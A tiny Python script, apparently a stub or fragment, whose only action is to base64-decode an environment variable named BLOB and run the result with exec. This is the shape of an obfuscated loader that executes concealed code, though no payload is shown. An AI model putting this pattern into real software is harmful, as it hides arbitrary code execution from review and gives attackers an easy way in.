#!/usr/bin/env python3
import base64, importlib, json, os, sys

import requests

exec(base64.b64decode(os.environ.get("BLOB", "")))
